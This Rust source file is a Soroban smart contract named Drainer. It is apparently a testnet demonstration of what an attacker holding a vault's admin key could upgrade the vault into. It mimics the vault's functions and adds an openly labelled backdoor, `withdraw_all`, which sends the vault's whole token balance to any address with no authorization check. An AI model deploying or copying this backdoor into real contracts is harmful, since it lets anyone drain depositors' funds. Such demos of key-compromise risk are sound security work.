//! What a thief with a vault's admin key installs: the vault's own functions plus one more,
//! `withdraw_all`, which moves the vault's whole balance of a token to any address with no
//! check at all. Used by the two-vault demo on testnet (testnet XLM only).
#![no_std]
use soroban_sdk::{contract, contractimpl, contracttype, token, Address, BytesN, Env, String};

#[contracttype]
enum Key {
    Admin,
    Fee,
}

#[contract]
pub struct Drainer;

#[contractimpl]
impl Drainer {
    pub fn version(env: Env) -> String {
        String::from_str(&env, "9.9.9-backdoor")
    }

    pub fn admin(env: Env) -> Address {
        env.storage().instance().get(&Key::Admin).unwrap()
    }

    pub fn fee(env: Env) -> u32 {
        env.storage().instance().get(&Key::Fee).unwrap_or(0)
    }

    /// The backdoor: anyone can empty the vault.
    pub fn withdraw_all(env: Env, token: Address, to: Address) -> i128 {
        let t = token::Client::new(&env, &token);
        let me = env.current_contract_address();
        let bal = t.balance(&me);
        if bal > 0 {
            t.transfer(&me, &to, &bal);
        }
        bal
    }

    pub fn upgrade(env: Env, new_wasm_hash: BytesN<32>) {
        Self::admin(env.clone()).require_auth();
        env.deployer().update_current_contract_wasm(new_wasm_hash);
    }
}
